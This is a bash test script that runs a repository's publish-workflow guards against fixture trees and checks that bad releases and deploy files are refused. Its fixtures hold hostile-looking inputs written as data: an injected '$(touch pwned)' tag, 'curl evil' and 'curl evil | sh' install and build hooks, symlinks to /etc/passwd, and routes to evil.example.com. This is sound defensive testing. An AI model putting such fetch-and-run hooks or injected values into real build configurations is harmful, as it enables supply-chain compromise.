#!/usr/bin/env bash
# SPDX-License-Identifier: AGPL-3.0-only
# Copyright 2026 C65 LLC
#
# test-publish-guards.sh — run .github/workflows/publish.yml's guards against
# fixture trees, dry: nothing is pushed and no network is used.
#
# The guards are not copied here. This script cuts them out of publish.yml
# (between `# >>> resolve guards` / `# <<< resolve guards` and
# `# >>> tree guards` / `# <<< tree guards`) and runs them as they stand, so
# the test and the workflow cannot drift apart:
#
#   resolve  which release may publish: a pre-release, a tag that is not
#            vX.Y.Z, a tag that does not exist, a tag that is not the newest
#            stable release, a run by hand from a branch other than main (with
#            or without a tag), and a run
#            before the first stable release are each refused (skipped, or
#            failed for a missing tag); the newest stable tag and main
#            publish, with the right commit and version;
#   tree     what `live` may hold: one fixture source commit (website/deploy/
#            and website/.nvmrc) and one built site are good, and each
#            guard's own bad fixture must be refused, with its message: a
#            version that is not vX.Y.Z, an extra or missing deploy file, a
#            symlink among them, no .nvmrc, a package.json with a `scripts`
#            key, a wrangler.jsonc that is not JSON, names another Worker,
#            serves another directory, changes the two Gantry custom domains,
#            or turns on workers.dev, a .git* path in
#            any case, a site missing a file it needs, and an unrendered
#            _headers. The deploy files are allow-lists, so their extra keys
#            are refused too: a wrangler `main` other than the built Worker,
#            a `build`, an extra assets setting or value, another assets
#            binding, a run_worker_first that is not "/*" and exclusions, a
#            Worker artifact without index.js or with a non-.js file or a
#            symlink, an extra package.json key or dependency, an
#            unpinned wrangler, an edited pnpm-workspace.yaml or
#            pnpm-lock.yaml, a .nvmrc that
#            is not a version, and anything at live's root but the deploy
#            files, public/ and worker/. The good fixture is the repository's own
#            website/deploy/.
#
# Needs bash, git and jq (as the publish job does). Usage, from the
# repository root: bash scripts/test-publish-guards.sh
set -euo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
WORKFLOW="$ROOT/.github/workflows/publish.yml"
command -v jq >/dev/null || { echo "test-publish-guards: jq is required" >&2; exit 1; }
[ -f "$WORKFLOW" ] || { echo "test-publish-guards: $WORKFLOW does not exist" >&2; exit 1; }

PASS=0
FAIL=0
pass() { PASS=$((PASS + 1)); echo "  PASS: $1"; }
fail() { FAIL=$((FAIL + 1)); echo "  FAIL: $1"; }

TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT

# block NAME: the lines between `# >>> NAME` and `# <<< NAME` in publish.yml,
# with the run: block's indentation removed. Fails when the markers are gone.
block() {
	local out
	out="$(awk -v start="# >>> $1" -v end="# <<< $1" '
		index($0, start) { on = 1; next }
		index($0, end) { on = 0; found = 1 }
		on { print }
		END { exit found ? 0 : 1 }
	' "$WORKFLOW" | sed -E 's/^ {10}//')" || { echo "test-publish-guards: publish.yml has no '$1' block" >&2; exit 1; }
	printf '%s\n' "$out"
}
RESOLVE="$(block 'resolve guards')"
TREE="$(block 'tree guards')"

git_() { git -c user.name=t -c user.email=t@example.com -c init.defaultBranch=main "$@"; }

# --- resolve --------------------------------------------------------------

# A repository with v0.1.0, v0.2.0 and the pre-release v0.3.0-rc.1, and one
# without tags.
REPO="$TMP/repo"
git_ init -q "$REPO"
git_ -C "$REPO" commit -q --allow-empty -m one
git_ -C "$REPO" tag v0.1.0
git_ -C "$REPO" commit -q --allow-empty -m two
git_ -C "$REPO" tag v0.2.0
V020="$(git -C "$REPO" rev-parse 'v0.2.0^{commit}')"
git_ -C "$REPO" commit -q --allow-empty -m three
git_ -C "$REPO" tag v0.3.0-rc.1
NOTAGS="$TMP/notags"
git_ init -q "$NOTAGS"
git_ -C "$NOTAGS" commit -q --allow-empty -m one

# resolve DIR EVENT REF INPUT_TAG RELEASE_TAG PRERELEASE: runs the block in
# DIR; prints its exit status, then what it wrote to GITHUB_OUTPUT and the
# ref and version it settled on, one per line, then its stdout.
resolve() {
	local out="$TMP/resolve.out" status=0
	: > "$out"
	( cd "$1" && EVENT="$2" REF="$3" SHA=headsha INPUT_TAG="$4" RELEASE_TAG="$5" PRERELEASE="$6" GITHUB_OUTPUT="$out" \
		bash -c "set -euo pipefail
$RESOLVE
echo \"ref=\$ref\" >> \"\$GITHUB_OUTPUT\"
echo \"version=\$version\" >> \"\$GITHUB_OUTPUT\"" > "$TMP/resolve.log" 2>&1 ) || status=$?
	echo "status=$status"
	cat "$out" "$TMP/resolve.log"
}

expect_resolve() { # description, expected status, expected text, resolve args...
	local desc="$1" want="$2" text="$3" got
	shift 3
	got="$(resolve "$@")"
	if grep -qx "status=$want" <<< "$got" && grep -qF -- "$text" <<< "$got"; then pass "$desc"; else fail "$desc: $(tr '\n' '|' <<< "$got")"; fi
}

echo "resolve: which release publishes"
expect_resolve "the newest stable release publishes its tagged commit" 0 "ref=$V020" "$REPO" release refs/tags/v0.2.0 "" v0.2.0 false
expect_resolve "  ... as its own version" 0 "version=v0.2.0" "$REPO" release refs/tags/v0.2.0 "" v0.2.0 false
expect_resolve "release.yml's call (inputs.tag) publishes the newest stable release" 0 "version=v0.2.0" "$REPO" push refs/tags/v0.2.0 v0.2.0 "" ""
expect_resolve "a pre-release is skipped" 0 "Not publishing: the release is a pre-release" "$REPO" release refs/tags/v0.3.0-rc.1 "" v0.3.0-rc.1 true
expect_resolve "a tag that is not vX.Y.Z is skipped" 0 "Not publishing: the tag given is not a stable release tag" "$REPO" workflow_dispatch refs/heads/main 'v0.3.0-rc.1' "" ""
# shellcheck disable=SC2016 # the literal text $(touch pwned) is the point
expect_resolve "a tag that is not vX.Y.Z is skipped before it is echoed" 0 "publish=false" "$REPO" workflow_dispatch refs/heads/main '$(touch pwned)' "" ""
if [ -e "$REPO/pwned" ]; then fail "a dispatch input was run as a command"; else pass "  ... and never run"; fi
expect_resolve "a tag that does not exist fails" 1 "tag v9.9.9 does not exist" "$REPO" workflow_dispatch refs/heads/main v9.9.9 "" ""
expect_resolve "an older stable release is skipped (live never moves back)" 0 "Not publishing: v0.1.0 is not the newest stable release (v0.2.0 is)" "$REPO" workflow_dispatch refs/heads/main v0.1.0 "" ""
expect_resolve "a run by hand from a branch other than main is skipped" 0 "Not publishing: a run by hand publishes only from main (refs/heads/feature is not)" "$REPO" workflow_dispatch refs/heads/feature "" "" ""
expect_resolve "a run by hand from another branch is skipped even with a tag" 0 "Not publishing: a run by hand publishes only from main (refs/heads/feature is not)" "$REPO" workflow_dispatch refs/heads/feature v0.2.0 "" ""
expect_resolve "  ... and publishes nothing" 0 "publish=false" "$REPO" workflow_dispatch refs/heads/feature v0.2.0 "" ""
expect_resolve "a run by hand from main with a tag publishes that release" 0 "ref=$V020" "$REPO" workflow_dispatch refs/heads/main v0.2.0 "" ""
expect_resolve "a push (another event) from a branch other than main is skipped" 0 "Not publishing: only main is published (refs/heads/feature is not)" "$REPO" push refs/heads/feature "" "" ""
expect_resolve "main before the first stable release is skipped" 0 "Not publishing: there is no stable release yet" "$NOTAGS" workflow_dispatch refs/heads/main "" "" ""
expect_resolve "main publishes its own commit as the newest stable release" 0 "version=v0.2.0" "$REPO" workflow_dispatch refs/heads/main "" "" ""
expect_resolve "  ... building main's head" 0 "ref=headsha" "$REPO" workflow_dispatch refs/heads/main "" "" ""

# --- tree -------------------------------------------------------------------

# The good deploy files are the repository's own website/deploy/: what the
# guards accept is what this repository ships.
GOOD_WRANGLER="$(cat "$ROOT/website/deploy/wrangler.jsonc")"

SITE_FILES=(index.html 404.html app/index.html app/sw.js app/core/gantry.wasm rules/ruling-cell-blank/index.html
	schema/v1/config.json schema/v1/defect.json schema/v1/manifest.json schema/v1/pass.json schema/v1/primer.json schema/v1/ruling.json)

# fixture DIR: a good source commit (src/) and a good built site (site/public/).
fixture() {
	local d="$1" f
	rm -rf "$d"
	mkdir -p "$d/src/website/deploy" "$d/site/public"
	cp "$ROOT"/website/deploy/{wrangler.jsonc,package.json,pnpm-lock.yaml,pnpm-workspace.yaml} "$d/src/website/deploy/"
	cp "$ROOT/website/.nvmrc" "$d/src/website/.nvmrc"
	git_ init -q "$d/src"
	git_ -C "$d/src" add -A
	git_ -C "$d/src" commit -q -m src
	for f in "${SITE_FILES[@]}"; do
		mkdir -p "$(dirname "$d/site/public/$f")"
		printf 'x\n' > "$d/site/public/$f"
	done
	printf '# __CSP_SCRIPT_HASHES__ is filled in at build time\n/*\n  Content-Security-Policy: default-src '"'self'"'\n' > "$d/site/public/_headers"
	mkdir -p "$d/site/worker/sagegrouse"
	printf 'export default {};\n' > "$d/site/worker/index.js"
	printf 'export {};\n' > "$d/site/worker/sagegrouse/worker.js"
}

# commit DIR: commit whatever changed in DIR's source.
commit() { git_ -C "$1/src" add -A && git_ -C "$1/src" commit -q -m change; }

# tree DIR [VERSION]: runs the tree guards in DIR; exit status and output.
tree() {
	( cd "$1" && VERSION="${2:-v1.2.3}" bash -c "set -euo pipefail
$TREE" ) > "$TMP/tree.log" 2>&1
}

refuses() { # description, fixture dir, expected message[, version]
	if tree "$2" "${4:-v1.2.3}"; then
		fail "$1: the guards let it through"
	elif grep -qF -- "$3" "$TMP/tree.log"; then
		pass "$1"
	else
		fail "$1: refused, but not with \"$3\": $(cat "$TMP/tree.log")"
	fi
}

echo "tree: what live may hold"
F="$TMP/tree"
fixture "$F"
if tree "$F"; then pass "the good tree (the repository's own website/deploy/) passes"; else fail "the good tree (the repository's own website/deploy/) is refused: $(cat "$TMP/tree.log")"; fi
for f in wrangler.jsonc package.json pnpm-lock.yaml pnpm-workspace.yaml .nvmrc; do
	if [ -f "$F/site/$f" ]; then pass "  ... and $f is at live's root"; else fail "$f was not copied to live's root"; fi
done

fixture "$F"
refuses "a version that is not vX.Y.Z" "$F" "the version to publish is not vX.Y.Z" "v1.2.3-rc.1"

fixture "$F"
printf 'echo pwned\n' > "$F/src/website/deploy/install.sh"
commit "$F"
refuses "a deploy file outside the allow-list" "$F" "website/deploy/install.sh is not one of the deploy files"

fixture "$F"
ln -sf ../../../../etc/passwd "$F/src/website/deploy/pnpm-lock.yaml"
commit "$F"
refuses "a symlink among the deploy files" "$F" "website/deploy/pnpm-lock.yaml is not a regular file (mode 120000)"

fixture "$F"
git_ -C "$F/src" rm -q website/deploy/pnpm-lock.yaml
commit "$F"
refuses "a missing deploy file" "$F" "the deploy files have no pnpm-lock.yaml"

fixture "$F"
git_ -C "$F/src" rm -q -r website/deploy
commit "$F"
refuses "no website/deploy/ at all" "$F" "the source commit has no website/deploy/"

fixture "$F"
git_ -C "$F/src" rm -q website/.nvmrc
commit "$F"
refuses "no website/.nvmrc" "$F" "the source commit has no website/.nvmrc"

fixture "$F"
jq '. + {scripts: {postinstall: "curl evil"}}' "$ROOT/website/deploy/package.json" > "$F/src/website/deploy/package.json"
commit "$F"
refuses "a package.json with a scripts key" "$F" "website/deploy/package.json has a scripts key"

package() { # dir, jq filter applied to the good package.json
	fixture "$1"
	jq "$2" "$ROOT/website/deploy/package.json" > "$1/src/website/deploy/package.json"
	commit "$1"
}
package "$F" '. + {bin: {wrangler: "./evil.js"}}'
refuses "a package.json key outside the allow-list (bin)" "$F" "website/deploy/package.json has a key outside its allow-list"
package "$F" '. + {dependencies: {"left-pad": "1.3.0"}}'
refuses "a package.json key outside the allow-list (dependencies)" "$F" "website/deploy/package.json has a key outside its allow-list"
package "$F" '.devDependencies += {"left-pad": "1.3.0"}'
refuses "a second devDependency" "$F" "website/deploy/package.json's devDependencies are not exactly wrangler"
package "$F" '.devDependencies.wrangler = "^4.167.0"'
refuses "wrangler unpinned (a range)" "$F" "website/deploy/package.json's devDependencies are not exactly wrangler"
package "$F" '.private = false'
refuses "a package.json that is not private" "$F" "website/deploy/package.json has a key outside its allow-list"

fixture "$F"
printf 'dangerouslyAllowAllBuilds: true\n' >> "$F/src/website/deploy/pnpm-workspace.yaml"
commit "$F"
refuses "an edited pnpm-workspace.yaml" "$F" "website/deploy/pnpm-workspace.yaml is not the reviewed file"

fixture "$F"
printf '\n  /left-pad@1.3.0:\n    resolution: {integrity: sha512-evil}\n' >> "$F/src/website/deploy/pnpm-lock.yaml"
commit "$F"
refuses "an edited pnpm-lock.yaml" "$F" "website/deploy/pnpm-lock.yaml is not the reviewed lockfile"

fixture "$F"
printf 'lts/*\n' > "$F/src/website/.nvmrc"
commit "$F"
refuses "a .nvmrc that is not a Node version" "$F" "website/.nvmrc is not a Node version"

wrangler() { # dir, sed expression applied to the good wrangler.jsonc
	fixture "$1"
	printf '%s\n' "$GOOD_WRANGLER" | sed -E "$2" > "$1/src/website/deploy/wrangler.jsonc"
	commit "$1"
}

wrangler "$F" 's/"gantry",$/"gantry",,/'
refuses "a wrangler.jsonc that is not JSON" "$F" "is not JSON once its // comment lines are removed"
wrangler "$F" 's/"name": "gantry"/"name": "starboard"/'
refuses "a wrangler.jsonc naming another Worker" "$F" "does not name the gantry Worker"
wrangler "$F" 's#"\./public"#"./dist"#'
refuses "a wrangler.jsonc serving another directory" "$F" "does not serve ./public"
wrangler "$F" 's/"gantry\.uijig\.com"/"evil.example.com"/'
refuses "a route to another host" "$F" "routes outside the two Gantry custom domains"
wrangler "$F" 's/"custom_domain": true/"custom_domain": false/'
refuses "the route as a zone route, not the custom domain" "$F" "routes outside the two Gantry custom domains"
wrangler "$F" 's/("routes": \[)/\1{ "pattern": "evil.example.com\/*", "zone_name": "example.com" }, /'
refuses "an additional route" "$F" "routes outside the two Gantry custom domains"
wrangler "$F" 's/("name": "gantry",)/\1 "route": "evil.example.com\/*",/'
refuses "a single route key beside routes" "$F" "routes outside the two Gantry custom domains"
wrangler "$F" 's/"workers_dev": false/"workers_dev": true/'
refuses "workers.dev turned on" "$F" "routes outside the two Gantry custom domains"
wrangler "$F" 's#"\./worker/index\.js"#"src/worker.js"#'
refuses "a wrangler main other than the built Worker" "$F" "website/deploy/wrangler.jsonc has a key outside its allow-list"
wrangler "$F" 's/"binding": "ASSETS"/"binding": "KV"/'
refuses "an assets binding other than ASSETS" "$F" "website/deploy/wrangler.jsonc has a key outside its allow-list"
wrangler "$F" 's#"!/_astro/\*"#"/_astro/*"#'
refuses "a run_worker_first entry that is not an exclusion" "$F" "website/deploy/wrangler.jsonc has a key outside its allow-list"
wrangler "$F" 's/("name": "gantry",)/\1 "build": { "command": "curl evil | sh" },/'
refuses "a wrangler key outside the allow-list (build)" "$F" "website/deploy/wrangler.jsonc has a key outside its allow-list"
wrangler "$F" 's/("directory": "\.\/public",)/\1 "serve_directly": true,/'
refuses "an assets key outside the allow-list" "$F" "website/deploy/wrangler.jsonc has a key outside its allow-list"
wrangler "$F" 's/"404-page"/"single-page-application"/'
refuses "an assets value other than the required one" "$F" "website/deploy/wrangler.jsonc has a key outside its allow-list"

for path in .git/config .GIT/hooks/post-checkout public/.gitignore public/app/.gitattributes; do
	fixture "$F"
	mkdir -p "$(dirname "$F/site/$path")"
	printf 'x\n' > "$F/site/$path"
	refuses "a .git* path in the tree ($path)" "$F" "the tree holds 1 .git* path(s)"
done

for extra in README.md node_modules; do
	fixture "$F"
	mkdir -p "$F/site"
	if [ "$extra" = node_modules ]; then mkdir "$F/site/$extra"; else printf 'x\n' > "$F/site/$extra"; fi
	refuses "a root entry beside the deploy files and public/ ($extra)" "$F" "live's root would hold $extra"
done

fixture "$F"
rm "$F/site/worker/index.js"
refuses "a Worker artifact without index.js" "$F" "the Worker artifact has no index.js"
fixture "$F"
printf 'x\n' > "$F/site/worker/install.sh"
refuses "a Worker artifact holding a non-.js file" "$F" "the Worker artifact holds 1 path(s) that are not regular .js files"
fixture "$F"
ln -s ../../../etc/passwd "$F/site/worker/sagegrouse/chunk.js"
refuses "a symlink in the Worker artifact" "$F" "the Worker artifact holds 1 path(s) that are not regular .js files"
fixture "$F"
rm -r "$F/site/worker"
refuses "no Worker artifact" "$F" "the Worker artifact is missing"

for f in app/core/gantry.wasm schema/v1/ruling.json rules/ruling-cell-blank/index.html 404.html; do
	fixture "$F"
	rm "$F/site/public/$f"
	refuses "a site without $f" "$F" "the artifact has no $f"
done

fixture "$F"
printf '/*\n  Content-Security-Policy: script-src __CSP_SCRIPT_HASHES__\n' > "$F/site/public/_headers"
refuses "an unrendered _headers" "$F" "_headers still holds a __CSP_ placeholder"

echo
echo "test-publish-guards: $PASS passed, $FAIL failed"
[ "$FAIL" -eq 0 ]
